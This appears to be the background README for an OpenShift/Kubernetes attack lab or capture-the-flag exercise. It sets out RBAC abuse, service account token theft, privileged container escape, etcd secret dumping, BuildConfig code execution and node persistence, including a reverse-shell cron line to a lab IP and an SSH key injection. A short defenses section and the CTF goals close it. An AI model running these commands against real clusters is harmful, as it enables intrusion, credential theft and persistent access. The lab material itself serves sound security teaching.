# OpenShift / Kubernetes Attack Lab — Background

## Why OpenShift

OpenShift is Red Hat's enterprise Kubernetes distribution. Compared to vanilla k8s it adds:

- **Security Context Constraints (SCCs)** — OpenShift's replacement for PodSecurityPolicy. Controls what a pod can do at the kernel level. Misconfigured SCCs are the #1 container escape vector on OpenShift.
- **OAuth server** — Built-in identity provider. Misconfigured OAuth or leaked tokens grant cluster-level access.
- **Routes** — OpenShift's Ingress abstraction. Exposes services via the HAProxy-based router. Wildcard routes can be weaponized for cross-namespace traffic interception.
- **BuildConfigs** — Triggers image builds from source. `source` strategy builds run arbitrary code as a `system:build` service account. Injecting a malicious repo into a BuildConfig = RCE in the build pod.
- **ImageStreams** — Image references that can be poisoned via registry confusion or pull secret theft.
- **Operators** — CRD-driven controllers. Operator service accounts often have overly broad RBAC because the operator needs to manage cluster-wide resources.

## The OpenShift Attack Surface

### 1. RBAC Abuse
The most common critical finding in k8s pentests. Key primitives:

| Permission | What it enables |
|---|---|
| `get secrets` on any namespace | Direct credential extraction |
| `create pods` | Schedule a privileged pod, escape to node |
| `exec` into running pods | Code execution in workloads |
| `bind`/`escalate` verbs | Escalate to higher ClusterRole without owning it |
| `impersonate` | Act as any user/serviceaccount |
| `create clusterrolebindings` | Grant yourself cluster-admin |
| `list nodes` | Map cluster topology, find unpatched nodes |

Enumerate with:
```bash
kubectl auth can-i --list --as=system:serviceaccount:vuln-app:vuln-app-sa
kubescape scan framework nsa --exclude-namespaces kube-system
```

### 2. Service Account Token Theft
Every pod gets a service account token mounted at `/var/run/secrets/kubernetes.io/serviceaccount/token`.
If the pod has network access to the API server, that token is reusable:
```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
kubectl --token=$TOKEN --server=https://api.lab.local:6443 --insecure-skip-tls-verify auth can-i --list
```

In OpenShift 4.x, short-lived tokens (projected volumes) are the default. Older configs still use long-lived tokens.

### 3. Privileged Container → Node Escape

A container with `privileged: true` + `hostPID: true` owns the node:
```bash
# From inside a privileged container
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
# Now running as root in the host namespace
```

With a `hostPath: /` mount:
```bash
# chroot into host filesystem
chroot /host bash
# steal kubelet certs → forge node identity → impersonate any pod
```

### 4. etcd Access = Full Cluster Compromise

etcd stores all k8s secrets unencrypted by default. Direct access:
```bash
ETCDCTL_API=3 etcdctl \
  --endpoints=https://127.0.0.1:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  get /registry/secrets --prefix --keys-only

# Decode a specific secret
etcdctl get /registry/secrets/default/db-creds | strings
```

If etcd is exposed on a NodePort or has client-cert auth disabled, this works from the attacker VM.

### 5. OpenShift BuildConfig RCE

A BuildConfig with the `source` strategy executes the build in a pod using the build service account:
```bash
# Trigger build from a malicious git repo
oc start-build vuln-build --from-repo=https://attacker-controlled-repo

# Or inject environment variables to exfiltrate secrets
oc set env bc/vuln-build SECRET=$(oc get secret db-creds -o jsonpath='{.data.password}' | base64 -d)
```

The build pod runs with `system:build` privileges. In misconfigs, it can mount the host and escape.

### 6. SCC Privilege Escalation (OpenShift-specific)

SCCs are admission controllers. If a namespace admin can create a pod with a permissive SCC:
```bash
# Check which SCCs you can use
oc adm policy who-can use scc privileged

# Request privileged SCC via annotation
kubectl run escape --image=alpine \
  --annotations='openshift.io/scc: privileged' \
  --overrides='{"spec":{"hostPID":true,"containers":[{"name":"escape","image":"alpine","securityContext":{"privileged":true}}]}}'
```

### 7. Secret Exfiltration via API

With `get secrets` on a namespace:
```bash
# Dump all secrets
kubectl get secrets -A -o json | jq '.items[] | {name:.metadata.name, ns:.metadata.namespace, data:.data}'

# Decode
echo "base64string" | base64 -d
```

With etcd access: all secrets cluster-wide, including service account signing keys.

### 8. Lateral Movement via Pod Network

From a compromised pod, scan the pod network for other services:
```bash
nmap -sn 10.244.0.0/16 2>/dev/null | grep "report for"
# Probe internal services not exposed via Routes
curl http://172.30.0.1/api/v1/namespaces   # internal k8s API via cluster IP
```

### 9. Node-Level Persistence

After escaping to the node:
```bash
# Add SSH key to root
echo "ssh-rsa AAAA..." >> /host/root/.ssh/authorized_keys

# Install a reverse shell cron on the host
echo "* * * * * root bash -i >& /dev/tcp/192.168.100.20/4444 0>&1" \
  >> /host/etc/cron.d/k8s-maint

# Steal kubelet client cert for persistent node identity
cat /host/var/lib/kubelet/pki/kubelet-client-current.pem
```

## Attack Chains in This Lab

### Chain 1: External → Cluster Admin
1. Port scan the cluster (`nmap 192.168.100.10`)
2. Discover exposed dashboard or API without auth
3. Use anonymous ServiceAccount → escalate via RBAC misconfiguration
4. Create ClusterRoleBinding → cluster-admin

### Chain 2: Low-Priv Pod → Node Escape → Full Cluster
1. Exec into `vuln-app` pod (service account has `exec` rights)
2. Read mounted ServiceAccount token
3. Token has `create pods` on `kube-system`
4. Schedule privileged pod with `hostPath: /`
5. `nsenter` into host namespace
6. Steal kubeconfig from `/root/.kube/config`
7. Access API as admin → extract all secrets

### Chain 3: BuildConfig RCE → Secret Extraction
1. Find exposed `oc` endpoint or CI/CD token with `edit` access
2. Create a BuildConfig pointing at attacker-controlled git repo
3. Embed reverse shell in build scripts
4. Build pod executes → shell on build pod
5. Read secrets from mounted volumes + API

## What Defense Looks Like

- SCCs enforced at `restricted` level (no privileged, no hostPID, no hostNetwork)
- Service account tokens projected (short-lived, audience-bound)
- Network policies restricting pod-to-pod and pod-to-API egress
- etcd encrypted at rest (`--encryption-provider-config`)
- RBAC principle of least privilege — no wildcard verbs
- Audit logging on API server with alerts on sensitive operations
- OPA/Gatekeeper policies blocking privileged pod creation

## Success Conditions

- Extract the content of the `flag` secret in the `ctf` namespace
- Achieve `cluster-admin` from the `attacker` VM starting with no credentials
- Escape a container to the node filesystem and read `/etc/shadow`
- Access the etcd database and decode a secret without using the k8s API
